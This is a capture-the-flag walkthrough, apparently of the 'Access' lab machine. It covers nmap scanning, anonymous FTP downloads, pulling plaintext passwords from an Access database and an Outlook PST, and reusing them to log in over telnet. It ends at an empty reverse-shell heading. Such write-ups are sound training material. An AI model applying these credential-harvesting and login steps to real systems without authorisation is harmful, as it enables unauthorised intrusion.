# Access - Easy Box

## Nmap Scan Results

```
$ sudo nmap -p- -T4 -sVC -oA nmap/access -vvv 10.129.103.15
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-14 17:41 EST
NSE: Loaded 157 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:41
Completed NSE at 17:41, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:41
Completed NSE at 17:41, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:41
Completed NSE at 17:41, 0.00s elapsed
Initiating Ping Scan at 17:41
Scanning 10.129.103.15 [4 ports]
Completed Ping Scan at 17:41, 0.02s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 17:41
Completed Parallel DNS resolution of 1 host. at 17:41, 0.01s elapsed
DNS resolution of 1 IPs took 0.01s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 17:41
Scanning 10.129.103.15 [65535 ports]
Discovered open port 21/tcp on 10.129.103.15
Discovered open port 80/tcp on 10.129.103.15
Discovered open port 23/tcp on 10.129.103.15
SYN Stealth Scan Timing: About 23.22% done; ETC: 17:43 (0:01:43 remaining)
SYN Stealth Scan Timing: About 59.50% done; ETC: 17:43 (0:00:42 remaining)
Completed SYN Stealth Scan at 17:42, 87.98s elapsed (65535 total ports)
Initiating Service scan at 17:42
Scanning 3 services on 10.129.103.15
Completed Service scan at 17:43, 6.35s elapsed (3 services on 1 host)
NSE: Script scanning 10.129.103.15.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:43
NSE: [ftp-bounce 10.129.103.15:21] PORT response: 501 Server cannot accept argument.
Completed NSE at 17:43, 5.11s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:43
Completed NSE at 17:43, 0.53s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:43
Completed NSE at 17:43, 0.00s elapsed
Nmap scan report for 10.129.103.15
Host is up, received echo-reply ttl 127 (0.018s latency).
Scanned at 2026-11-14 17:41:31 EST for 100s
Not shown: 65532 filtered tcp ports (no-response)
PORT   STATE SERVICE REASON          VERSION
21/tcp open  ftp     syn-ack ttl 127 Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: PASV failed: 425 Cannot open data connection.
23/tcp open  telnet  syn-ack ttl 127 Microsoft Windows XP telnetd
| telnet-ntlm-info:
|   Target_Name: ACCESS
|   NetBIOS_Domain_Name: ACCESS
|   NetBIOS_Computer_Name: ACCESS
|   DNS_Domain_Name: ACCESS
|   DNS_Computer_Name: ACCESS
|_  Product_Version: 6.1.7600
80/tcp open  http    syn-ack ttl 127 Microsoft IIS httpd 7.5
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: MegaCorp
|_http-server-header: Microsoft-IIS/7.5
Service Info: OSs: Windows, Windows XP; CPE: cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_xp

Host script results:
|_clock-skew: 0s

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:43
Completed NSE at 17:43, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:43
Completed NSE at 17:43, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:43
Completed NSE at 17:43, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 100.34 seconds
           Raw packets sent: 131139 (5.770MB) | Rcvd: 72 (3.152KB)
```

## Enumerating TCP port 21 (FTP)

I decided to enumerate each & every port in sequence, starting with the very first open port nmap found, i.e., TCP port 21 which is used by the `FTP` service. Since the nmap scan found that `Anonymous Login` is allowed on the host machine, I decided to move further with that.

```
Connected to 10.129.103.16.
220 Microsoft FTP Service
Name (10.129.103.16:akku): Anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> dir
425 Cannot open data connection.
200 PORT command successful.
125 Data connection already open; Transfer starting.
08-23-18  08:16PM       <DIR>          Backups
08-24-18  09:00PM       <DIR>          Engineer
226 Transfer complete.
ftp> cd Backups
250 CWD command successful.
ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
08-23-18  08:16PM              5652480 backup.mdb
226 Transfer complete.
ftp> get backup.mdb
local: backup.mdb remote: backup.mdb
200 PORT command successful.
125 Data connection already open; Transfer starting.
 81% |*************************************************************************                  |  4496 KiB    4.38 MiB/s    00:00 ETAftp: Reading from network: Interrupted system call
  0% |                                                                                           |    -1        0.00 KiB/s    --:-- ETA
550 The specified network name is no longer available.
WARNING! 16600 bare linefeeds received in ASCII mode.
File may not have transferred correctly.
ftp> cd ..
250 CWD command successful.
ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
08-23-18  08:16PM       <DIR>          Backups
08-24-18  09:00PM       <DIR>          Engineer
226 Transfer complete.
ftp> cd Engineer
250 CWD command successful.
ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
08-24-18  12:16AM                10870 Access Control.zip
226 Transfer complete.
ftp> get "Access Control.zip"
local: Access Control.zip remote: Access Control.zip
200 PORT command successful.
125 Data connection already open; Transfer starting.
100% |*******************************************************************************************| 10870       90.14 KiB/s    00:00 ETA
226 Transfer complete.
WARNING! 45 bare linefeeds received in ASCII mode.
File may not have transferred correctly.
10870 bytes received in 00:00 (81.58 KiB/s)
ftp> exit
221 Goodbye.
```

The FTP server had 2 interesting files, `backup.mdb` under the `Backups` directory & `Access Control.zip` under the `Engineer` directory. After downloading both the files from the FTP server, I decided to look into the files. I first ran the `file` command to see what kind of a file is the `backup.mdb` file.

```
$ file backup.mdb 
backup.mdb: Microsoft Access Database
```

After knowing that the `backup.mdb` file is a `Microsoft Access Database` file, I searched on goolge how to read the contents of the file.

![](images/image.png)

The very first result that popped up was the `mdbtools` from `Kali Linux Tools`. The `mdbtools` come preinstalled with `Parrot OS HTB Edition`. So, I decided to take a look into the toolset.

```
$ mdb-
mdb-array     mdb-export    mdb-hexdump   mdb-json      mdb-prop      mdb-schema    mdb-tables    
mdb-count     mdb-header    mdb-import    mdb-parsecsv  mdb-queries   mdb-sql       mdb-ver
```

There are a lot of tools for the `mdbtools` toolset. I decided to use the `mdb-sql` tool first, since the `backup.mdb` file was a `Microsoft Access Database` file.

```
$ mdb-sql backup.mdb
1 => list tables;
offset 7585302654976 is beyond EOF
Unable to bind columns from table MSysObjects (17 columns found)
+------------------------------+
|Tables                        |
+------------------------------+
+------------------------------+
No Rows retrieved
1 => exit
```

Unfortunately, I received absolutely nothing using the `mdb-sql` tool for some reason. Moving further, I used `mdb-tables` to extract information about the tables present in the `backup.mdb` file.

```
$ mdb-tables backup.mdb 
offset 7585302654976 is beyond EOF
Unable to bind columns from table MSysObjects (17 columns found)
File does not appear to be an Access database
```

And the command faile with the error message saying that the `backup.mdb` file is not even a `Access Database` file. Which seemed odd to me, cause when I ran the `file` command on the `backup.mdb` file, it said that the file was a `Microsoft Access Database` file. Which means that something unexpected must have happened when I downloaded the files. I decided to remove both the files that I downloaded from the FTP Server & download these files again through a different approach, i.e., by using the `wget` command this time.

```
$ rm backup.mdb Access\ Control.zip
$ mkdir ftp-files
$ cd ftp-files
```

I first googled to find out how exactly can I do so.

![](images/image-1.png)
![](images/image-2.png)

I opened the very first link to see how exactly can I download the files from an FTP Server through `wget` command. Moving further, I tried to download the files.

```
$ wget --ftp-user=anonymous --ftp-password=anonymous ftp://10.129.103.16
--2026-11-14 18:21:30--  ftp://10.129.103.16/
           => ‘.listing’
Connecting to 10.129.103.16:21... connected.
Logging in as anonymous ... Logged in!
==> SYST ... done.    ==> PWD ... done.
==> TYPE I ... done.  ==> CWD not needed.
==> PASV ...
Cannot initiate PASV transfer.
```

However, I received an error saying `Cannot initiate PASV transfer`, meaning that the passive transfer could not be initiated. So, I decided to use the `--no-passive-ftp` to remove the `passive` transfer mode.

```
$ wget --ftp-user=anonymous --ftp-password=anonymous --no-passive-ftp ftp://10.129.103.18
--2026-11-14 18:27:41--  ftp://10.129.103.18/
           => ‘.listing’
Connecting to 10.129.103.18:21... connected.
Logging in as anonymous ... Logged in!
==> SYST ... done.    ==> PWD ... done.
==> TYPE I ... done.  ==> CWD not needed.
==> PORT ... done.    ==> LIST ... done.

.listing                              [ <=>                                                          ]      97  --.-KB/s    in 0s      

==> PORT ... done.    ==> LIST ... done.

.listing                              [ <=>                                                          ]      97  --.-KB/s    in 0.05s   

2026-11-14 18:27:41 (3.58 KB/s) - ‘.listing’ saved [194]

Removed ‘.listing’.
Wrote HTML-ized index to ‘index.html’ [380].
```

And this time, the download went successfull. However, it didn't download the files at all.

```
$ ls
index.html
```

It only saved an `index.html` file. So, I decided to use the flag `--mirror` to mirror the files.

```
$ wget --ftp-user=anonymous --ftp-password=anonymous --no-passive-ftp --mirror ftp://10.129.103.18
--2026-11-14 18:31:24--  ftp://10.129.103.18/
           => ‘10.129.103.18/.listing’
Connecting to 10.129.103.18:21... connected.
Logging in as anonymous ... Logged in!
==> SYST ... done.    ==> PWD ... done.
==> TYPE I ... done.  ==> CWD not needed.
==> PORT ... done.    ==> LIST ... done.

10.129.103.18/.listing                [ <=>                                                          ]      97  --.-KB/s    in 0s

==> PORT ... done.    ==> LIST ... done.

10.129.103.18/.listing                [ <=>                                                          ]      97  --.-KB/s    in 0.05s

2026-11-14 18:31:25 (3.53 KB/s) - ‘10.129.103.18/.listing’ saved [194]

--2026-11-14 18:31:25--  ftp://10.129.103.18/Backups/
           => ‘10.129.103.18/Backups/.listing’
==> CWD (1) /Backups ... done.
==> PORT ... done.    ==> LIST ... done.

10.129.103.18/Backups/.listing        [ <=>                                                          ]      51  --.-KB/s    in 0s

2026-11-14 18:31:25 (8.96 MB/s) - ‘10.129.103.18/Backups/.listing’ saved [51]

--2026-11-14 18:31:25--  ftp://10.129.103.18/Backups/backup.mdb
           => ‘10.129.103.18/Backups/backup.mdb’
==> CWD not required.
==> PORT ... done.    ==> RETR backup.mdb ... done.
Length: 5652480 (5.4M)

10.129.103.18/Backups/backup.mdb  100%[=============================================================>]   5.39M  3.36MB/s    in 1.6s

2026-11-14 18:31:27 (3.36 MB/s) - ‘10.129.103.18/Backups/backup.mdb’ saved [5652480]

--2026-11-14 18:31:27--  ftp://10.129.103.18/Engineer/
           => ‘10.129.103.18/Engineer/.listing’
==> CWD (1) /Engineer ... done.
==> PORT ... done.    ==> LIST ... done.

10.129.103.18/Engineer/.listing       [ <=>                                                          ]      59  --.-KB/s    in 0s

2026-11-14 18:31:27 (4.19 MB/s) - ‘10.129.103.18/Engineer/.listing’ saved [59]

--2026-11-14 18:31:27--  ftp://10.129.103.18/Engineer/Access%20Control.zip
           => ‘10.129.103.18/Engineer/Access Control.zip’
==> CWD not required.
==> PORT ... done.    ==> RETR Access Control.zip ... done.
Length: 10870 (11K)

10.129.103.18/Engineer/Access Con 100%[=============================================================>]  10.62K  --.-KB/s    in 0.07s

2026-11-14 18:31:27 (151 KB/s) - ‘10.129.103.18/Engineer/Access Control.zip’ saved [10870]

FINISHED --2026-11-14 18:31:27--
Total wall clock time: 2.9s
Downloaded: 5 files, 5.4M in 1.7s (3.12 MB/s)
$ ls
10.129.103.18  index.html
```

This time, fortunately, the download did go through. It saved all the files inside a directory it created named `10.129.103.18` which is the IP Address of the host. I decided to move all the files inside the directory it created to my current working directory, which is `ftp-files`.

```
$ mv 10.129.103.18/* .
$ rm -rf 10.129.103.18
```

Now that the required files have been downloaded, I ran the same commands as earlier to see what happens this time.

```
$ mdb-tables Backups/backup.mdb 
acc_antiback acc_door acc_firstopen acc_firstopen_emp acc_holidays acc_interlock acc_levelset acc_levelset_door_group acc_linkageio acc_map acc_mapdoorpos acc_morecardempgroup acc_morecardgroup acc_timeseg acc_wiegandfmt ACGroup acholiday ACTimeZones action_log AlarmLog areaadmin att_attreport att_waitforprocessdata attcalclog attexception AuditedExc auth_group_permissions auth_message auth_permission auth_user auth_user_groups auth_user_user_permissions base_additiondata base_appoption base_basecode base_datatranslation base_operatortemplate base_personaloption base_strresource base_strtranslation base_systemoption CHECKEXACT CHECKINOUT dbbackuplog DEPARTMENTS deptadmin DeptUsedSchs devcmds devcmds_bak django_content_type django_session EmOpLog empitemdefine EXCNOTES FaceTemp iclock_dstime iclock_oplog iclock_testdata iclock_testdata_admin_area iclock_testdata_admin_dept LeaveClass LeaveClass1 Machines NUM_RUN NUM_RUN_DEIL operatecmds personnel_area personnel_cardtype personnel_empchange personnel_leavelog ReportItem SchClass SECURITYDETAILS ServerLog SHIFT TBKEY TBSMSALLOT TBSMSINFO TEMPLATE USER_OF_RUN USER_SPEDAY UserACMachines UserACPrivilege USERINFO userinfo_attarea UsersMachines UserUpdates worktable_groupmsg worktable_instantmsg worktable_msgtype worktable_usrmsg ZKAttendanceMonthStatistics acc_levelset_emp acc_morecardset ACUnlockComb AttParam auth_group AUTHDEVICE base_option dbapp_viewmodel FingerVein devlog HOLIDAYS personnel_issuecard SystemLog USER_TEMP_SCH UserUsedSClasses acc_monitor_log OfflinePermitGroups OfflinePermitUsers OfflinePermitDoors LossCard TmpPermitGroups TmpPermitUsers TmpPermitDoors ParamSet acc_reader acc_auxiliary STD_WiegandFmt CustomReport ReportField BioTemplate FaceTempEx FingerVeinEx TEMPLATEEx
```

Fortunately, this time the file didn't get corrupted for some reasons. I took a mental note of everything that happened until just now, so that in future I'd directly use the `wget` approach to download the files from the FTP Server right away, so that none of this bs happens. Moving further, I used the `mdb-sql` tool to get into the database file.

## Using mdb-sql to read the `backup.mdb` file

```
$ mdb-sql Backups/backup.mdb
1 => list tables;
+------------------------------+
|Tables                        |
+------------------------------+
|acc_antiback                  |
|acc_door                      |
|acc_firstopen                 |
|acc_firstopen_emp             |
|acc_holidays                  |
|acc_interlock                 |
|acc_levelset                  |
|acc_levelset_door_group       |
|acc_linkageio                 |
|acc_map                       |
|acc_mapdoorpos                |
|acc_morecardempgroup          |
|acc_morecardgroup             |
|acc_timeseg                   |
|acc_wiegandfmt                |
|ACGroup                       |
|acholiday                     |
|ACTimeZones                   |
|action_log                    |
|AlarmLog                      |
|areaadmin                     |
|att_attreport                 |
|att_waitforprocessdata        |
|attcalclog                    |
|attexception                  |
|AuditedExc                    |
|auth_group_permissions        |
|auth_message                  |
|auth_permission               |
|auth_user                     |
|auth_user_groups              |
|auth_user_user_permissions    |
|base_additiondata             |
|base_appoption                |
|base_basecode                 |
|base_datatranslation          |
|base_operatortemplate         |
|base_personaloption           |
|base_strresource              |
|base_strtranslation           |
|base_systemoption             |
|CHECKEXACT                    |
|CHECKINOUT                    |
|dbbackuplog                   |
|DEPARTMENTS                   |
|deptadmin                     |
|DeptUsedSchs                  |
|devcmds                       |
|devcmds_bak                   |
|django_content_type           |
|django_session                |
|EmOpLog                       |
|empitemdefine                 |
|EXCNOTES                      |
|FaceTemp                      |
|iclock_dstime                 |
|iclock_oplog                  |
|iclock_testdata               |
|iclock_testdata_admin_area    |
|iclock_testdata_admin_dept    |
|LeaveClass                    |
|LeaveClass1                   |
|Machines                      |
|NUM_RUN                       |
|NUM_RUN_DEIL                  |
|operatecmds                   |
|personnel_area                |
|personnel_cardtype            |
|personnel_empchange           |
|personnel_leavelog            |
|ReportItem                    |
|SchClass                      |
|SECURITYDETAILS               |
|ServerLog                     |
|SHIFT                         |
|TBKEY                         |
|TBSMSALLOT                    |
|TBSMSINFO                     |
|TEMPLATE                      |
|USER_OF_RUN                   |
|USER_SPEDAY                   |
|UserACMachines                |
|UserACPrivilege               |
|USERINFO                      |
|userinfo_attarea              |
|UsersMachines                 |
|UserUpdates                   |
|worktable_groupmsg            |
|worktable_instantmsg          |
|worktable_msgtype             |
|worktable_usrmsg              |
|ZKAttendanceMonthStatistics   |
|acc_levelset_emp              |
|acc_morecardset               |
|ACUnlockComb                  |
|AttParam                      |
|auth_group                    |
|AUTHDEVICE                    |
|base_option                   |
|dbapp_viewmodel               |
|FingerVein                    |
|devlog                        |
|HOLIDAYS                      |
|personnel_issuecard           |
|SystemLog                     |
|USER_TEMP_SCH                 |
|UserUsedSClasses              |
|acc_monitor_log               |
|OfflinePermitGroups           |
|OfflinePermitUsers            |
|OfflinePermitDoors            |
|LossCard                      |
|TmpPermitGroups               |
|TmpPermitUsers                |
|TmpPermitDoors                |
|ParamSet                      |
|acc_reader                    |
|acc_auxiliary                 |
|STD_WiegandFmt                |
|CustomReport                  |
|ReportField                   |
|BioTemplate                   |
|FaceTempEx                    |
|FingerVeinEx                  |
|TEMPLATEEx                    |
+------------------------------+
125 Rows retrieved
1 => describe table userinfo;
+------------------------------+--------------------+----------+
|Column Name                   |Type                |Size      |
+------------------------------+--------------------+----------+
|USERID                        |Long Integer        |4         |
|Badgenumber                   |Text                |100       |
|SSN                           |Text                |40        |
|Gender                        |Text                |16        |
|TITLE                         |Text                |40        |
|PAGER                         |Text                |40        |
|BIRTHDAY                      |DateTime            |8         |
|HIREDDAY                      |DateTime            |8         |
|street                        |Text                |160       |
|CITY                          |Text                |100       |
|STATE                         |Text                |100       |
|ZIP                           |Text                |100       |
|OPHONE                        |Text                |40        |
|FPHONE                        |Text                |40        |
|VERIFICATIONMETHOD            |Integer             |2         |
|DEFAULTDEPTID                 |Long Integer        |4         |
|SECURITYFLAGS                 |Integer             |2         |
|ATT                           |Integer             |2         |
|INLATE                        |Integer             |2         |
|OUTEARLY                      |Integer             |2         |
|OVERTIME                      |Integer             |2         |
|SEP                           |Integer             |2         |
|HOLIDAY                       |Integer             |2         |
|MINZU                         |Text                |16        |
|PASSWORD                      |Text                |40        |
|LUNCHDURATION                 |Integer             |2         |
|PHOTO                         |OLE                 |0         |
|mverifypass                   |Text                |20        |
|Notes                         |OLE                 |0         |
|privilege                     |Long Integer        |4         |
|InheritDeptSch                |Integer             |2         |
|InheritDeptSchClass           |Integer             |2         |
|AutoSchPlan                   |Integer             |2         |
|MinAutoSchInterval            |Long Integer        |4         |
|RegisterOT                    |Integer             |2         |
|InheritDeptRule               |Integer             |2         |
|EMPRIVILEGE                   |Integer             |2         |
|CardNo                        |Text                |40        |
|change_operator               |Text                |100       |
|change_time                   |DateTime            |8         |
|create_operator               |Text                |100       |
|create_time                   |DateTime            |8         |
|delete_operator               |Text                |100       |
|delete_time                   |DateTime            |8         |
|status                        |Long Integer        |4         |
|lastname                      |Text                |100       |
|AccGroup                      |Long Integer        |4         |
|TimeZones                     |Text                |100       |
|identitycard                  |Text                |100       |
|UTime                         |DateTime            |8         |
|Education                     |Text                |100       |
|OffDuty                       |Long Integer        |4         |
|DelTag                        |Long Integer        |4         |
|morecard_group_id             |Long Integer        |4         |
|set_valid_time                |Boolean             |0         |
|acc_startdate                 |DateTime            |8         |
|acc_enddate                   |DateTime            |8         |
|birthplace                    |Text                |100       |
|Political                     |Text                |100       |
|contry                        |Text                |100       |
|hiretype                      |Long Integer        |4         |
|email                         |Text                |100       |
|firedate                      |DateTime            |8         |
|isatt                         |Boolean             |0         |
|homeaddress                   |Text                |100       |
|emptype                       |Long Integer        |4         |
|bankcode1                     |Text                |100       |
|bankcode2                     |Text                |100       |
|isblacklist                   |Long Integer        |4         |
|Iuser1                        |Long Integer        |4         |
|Iuser2                        |Long Integer        |4         |
|Iuser3                        |Long Integer        |4         |
|Iuser4                        |Long Integer        |4         |
|Iuser5                        |Long Integer        |4         |
|Cuser1                        |Text                |100       |
|Cuser2                        |Text                |100       |
|Cuser3                        |Text                |100       |
|Cuser4                        |Text                |100       |
|Cuser5                        |Text                |100       |
|Duser1                        |DateTime            |8         |
|Duser2                        |DateTime            |8         |
|Duser3                        |DateTime            |8         |
|Duser4                        |DateTime            |8         |
|Duser5                        |DateTime            |8         |
|reserve                       |Long Integer        |4         |
|name                          |Text                |100       |
|OfflineBeginDate              |DateTime            |8         |
|OfflineEndDate                |DateTime            |8         |
|carNo                         |Text                |100       |
|carType                       |Text                |100       |
|carBrand                      |Text                |100       |
|carColor                      |Text                |100       |
+------------------------------+--------------------+----------+
92 Rows retrieved
1 => describe table UserACMachines;
+------------------------------+--------------------+----------+
|Column Name                   |Type                |Size      |
+------------------------------+--------------------+----------+
|UserID                        |Long Integer        |4         |
|Deviceid                      |Long Integer        |4         |
+------------------------------+--------------------+----------+
2 Rows retrieved
1 => describe table usersmachines
2 => go

+------------------------------+--------------------+----------+
|Column Name                   |Type                |Size      |
+------------------------------+--------------------+----------+
|ID                            |Long Integer        |4         |
|USERID                        |Long Integer        |4         |
|DEVICEID                      |Long Integer        |4         |
+------------------------------+--------------------+----------+
3 Rows retrieved
1 => describe table auth_user;
+------------------------------+--------------------+----------+
|Column Name                   |Type                |Size      |
+------------------------------+--------------------+----------+
|id                            |Long Integer        |4         |
|username                      |Text                |100       |
|password                      |Text                |100       |
|Status                        |Long Integer        |4         |
|last_login                    |DateTime            |8         |
|RoleID                        |Long Integer        |4         |
|Remark                        |Memo/Hyperlink      |0         |
+------------------------------+--------------------+----------+
7 Rows retrieved
1 => select username,password from auth_user;
+----------------------------------------------------------------------------------------------------+----------------------------------------------------------------------------------------------------+
|username                                                                                            |password                                                                                            |
+----------------------------------------------------------------------------------------------------+----------------------------------------------------------------------------------------------------+
|admin                                                                                               |admin                                                                                               |
|engineer                                                                                            |access4u@security                                                                                   |
|backup_admin                                                                                        |admin                                                                                               |
+----------------------------------------------------------------------------------------------------+----------------------------------------------------------------------------------------------------+
3 Rows retrieved
```

I was able to retrieve a couple of usernames & passwords from the `backup.mdb` file. I decided to save these credentials to `creds.txt` as I usually do.

```
$ cat creds.txt
admin:admin
engineer:access4u@security
backup_admin:admin
```

I didn't find anything interesting from the `backup.mdb` file anymore than I already had. So, I decided to move onto the `Access Control.zip` file.

## Enumerating the `Access Control.zip` file

```
$ 7z x Access\ Control.zip 

7-Zip 25.01 (x64) : Copyright (c) 1999-2025 Igor Pavlov : 2025-08-03
 64-bit locale=en_US.UTF-8 Threads:128 OPEN_MAX:1024, ASM

Scanning the drive for archives:
1 file, 10870 bytes (11 KiB)

Extracting archive: Access Control.zip
--
Path = Access Control.zip
Type = zip
Physical Size = 10870

    
Enter password (will not be echoed):
```

It asked me for a password. Since the zip file was inside the `Engineer` directory, I used the password for the user `engineer` I found from the `backup.mdb` file, which was `access4u@security`.

```
$ 7z x Access\ Control.zip 

7-Zip 25.01 (x64) : Copyright (c) 1999-2025 Igor Pavlov : 2025-08-03
 64-bit locale=en_US.UTF-8 Threads:128 OPEN_MAX:1024, ASM

Scanning the drive for archives:
1 file, 10870 bytes (11 KiB)

Extracting archive: Access Control.zip
--
Path = Access Control.zip
Type = zip
Physical Size = 10870

    
Enter password (will not be echoed):
Everything is Ok

Size:       271360
Compressed: 10870
$ ls
'Access Control.pst'  'Access Control.zip'
```

And the password attempt was successful & a file named `Access Control.pst` was extracted from the zip file. I ran the `file` command on it to see what kind of a file it is.

```
$ file Access\ Control.pst
Access Control.pst: Microsoft Outlook Personal Storage (>=2003, Unicode, version 23), dwReserved1=0x234, dwReserved2=0x22f3a, bidUnused=0000000000000000, dwUnique=0x39, 271360 bytes, bCryptMethod=1, CRC32 0x744a1e2e
```

Turns out, it was a `Microsoft Outlook Personal Storage` file. I searched on google for how to read the contents of such a file.

![](images/image-3.png)

Once again, a search result with a `Kali Linux Tools` website popped up listing the `libpst` toolset. So, I went ahead & installed the toolset.

```
$ sudo apt search libpst
libpst-dev/parrot 0.6.76-1.2 amd64
  library for reading Microsoft Outlook PST files (development files)

libpst4t64/parrot 0.6.76-1.2 amd64
  library for reading Microsoft Outlook PST files

libpstoedit-dev/parrot 4.02-1+b1 amd64
  PostScript to editable vector graphics library (development files)

libpstoedit0t64/parrot 4.02-1+b1 amd64
  PostScript to editable vector graphics library (runtime files)

libpstreams-dev/parrot,parrot 1.0.3-1 all
  C++ iostream interface to POSIX process I/O

pst-utils/parrot 0.6.76-1.2 amd64
  tools for reading Microsoft Outlook PST files
$ sudo apt install libpst-dev
$ sudo apt install pst-utils
[...snip...]
```

After completing the installation of the `pst-utils` & `libpst4t64` toolset, I went ahead & used the utilites such as `readpst`.

```
$ readpst Access\ Control.pst
Opening PST file and indexes...
Processing Folder "Deleted Items"
        "Access Control" - 2 items done, 0 items skipped.
$ ls
'Access Control.mbox'  'Access Control.pst'  'Access Control.zip'
$ cat Access\ Control.mbox
From "john@megacorp.com" Thu Aug 23 19:44:07 2018
Status: RO
From: john@megacorp.com <john@megacorp.com>
Subject: MegaCorp Access Control System "security" account
To: 'security@accesscontrolsystems.com'
Date: Thu, 23 Aug 2018 23:44:07 +0000
MIME-Version: 1.0
Content-Type: multipart/mixed;
        boundary="--boundary-LibPST-iamunique-893775369_-_-"


----boundary-LibPST-iamunique-893775369_-_-
Content-Type: multipart/alternative;
        boundary="alt---boundary-LibPST-iamunique-893775369_-_-"

--alt---boundary-LibPST-iamunique-893775369_-_-
Content-Type: text/plain; charset="utf-8"

Hi there,



The password for the “security” account has been changed to 4Cc3ssC0ntr0ller.  Please ensure this is passed on to your engineers.



Regards,

John


--alt---boundary-LibPST-iamunique-893775369_-_-
Content-Type: text/html; charset="us-ascii"

<html xmlns:v="urn:schemas-microsoft-com:vml" xmlns:o="urn:schemas-microsoft-com:office:office" xmlns:w="urn:schemas-microsoft-com:office:word" xmlns:m="http://schemas.microsoft.com/office/2004/12/omml" xmlns="http://www.w3.org/TR/REC-html40"><head><meta http-equiv=Content-Type content="text/html; charset=us-ascii"><meta name=Generator content="Microsoft Word 15 (filtered medium)"><style><!--
/* Font Definitions */
@font-face
        {font-family:"Cambria Math";
        panose-1:0 0 0 0 0 0 0 0 0 0;}
@font-face
        {font-family:Calibri;
        panose-1:2 15 5 2 2 2 4 3 2 4;}
/* Style Definitions */
p.MsoNormal, li.MsoNormal, div.MsoNormal
        {margin:0in;
        margin-bottom:.0001pt;
        font-size:11.0pt;
        font-family:"Calibri",sans-serif;}
a:link, span.MsoHyperlink
        {mso-style-priority:99;
        color:#0563C1;
        text-decoration:underline;}
a:visited, span.MsoHyperlinkFollowed
        {mso-style-priority:99;
        color:#954F72;
        text-decoration:underline;}
p.msonormal0, li.msonormal0, div.msonormal0
        {mso-style-name:msonormal;
        mso-margin-top-alt:auto;
        margin-right:0in;
        mso-margin-bottom-alt:auto;
        margin-left:0in;
        font-size:11.0pt;
        font-family:"Calibri",sans-serif;}
span.EmailStyle18
        {mso-style-type:personal-compose;
        font-family:"Calibri",sans-serif;
        color:windowtext;}
.MsoChpDefault
        {mso-style-type:export-only;
        font-size:10.0pt;
        font-family:"Calibri",sans-serif;}
@page WordSection1
        {size:8.5in 11.0in;
        margin:1.0in 1.0in 1.0in 1.0in;}
div.WordSection1
        {page:WordSection1;}
--></style><!--[if gte mso 9]><xml>
<o:shapedefaults v:ext="edit" spidmax="1026" />
</xml><![endif]--><!--[if gte mso 9]><xml>
<o:shapelayout v:ext="edit">
<o:idmap v:ext="edit" data="1" />
</o:shapelayout></xml><![endif]--></head><body lang=EN-US link="#0563C1" vlink="#954F72"><div class=WordSection1><p class=MsoNormal>Hi there,<o:p></o:p></p><p class=MsoNormal><o:p>&nbsp;</o:p></p><p class=MsoNormal>The password for the &#8220;security&#8221; account has been changed to 4Cc3ssC0ntr0ller.&nbsp; Please ensure this is passed on to your engineers.<o:p></o:p></p><p class=MsoNormal><o:p>&nbsp;</o:p></p><p class=MsoNormal>Regards,<o:p></o:p></p><p class=MsoNormal>John<o:p></o:p></p></div></body></html>
--alt---boundary-LibPST-iamunique-893775369_-_---

----boundary-LibPST-iamunique-893775369_-_---
```

I found out from the mails that the password for the `security` account has been changed to `4Cc3ssC0ntr0ller`. I added it to my `creds.txt` file, for note taking purposes.

```
$ echo 'security:4Cc3ssC0ntr0ller' >> creds.txt
```

Since there was a `Telnet` service running on the host. I decided to try the credentials I found to try to login to the telnet service on the host.

## Logging in to the Telnet Service as the `security` User

```
$ telnet 10.129.103.18
Trying 10.129.103.18...
Connected to 10.129.103.18.
Escape character is '^]'.
Welcome to Microsoft Telnet Service 

login: engineer
password: 
Access Denied: Specified user is not a member of TelnetClients group.
Server administrator must add this user to the above group.

Telnet Server has closed the connection
Connection closed by foreign host.
$ telnet 10.129.103.18
Trying 10.129.103.18...
Connected to 10.129.103.18.
Escape character is '^]'.
Welcome to Microsoft Telnet Service 

login: security
password: 

*===============================================================
Microsoft Telnet Server.
*===============================================================
C:\Users\security>dir Desktop
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security\Desktop

08/28/2018  06:51 AM    <DIR>          .
08/28/2018  06:51 AM    <DIR>          ..
11/14/2026  11:25 PM                34 user.txt
               1 File(s)             34 bytes
               2 Dir(s)   3,347,070,976 bytes free

C:\Users\security>
```

And I was able to obtain the user flag, which was located at `C:\Users\security\Desktop\user.txt`. I, firstly, tried to list what kind of privileges I have as the `security` user.

```
C:\Users\security>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

## Obtaining a Reverse Shell as the `security` User for a better workflow

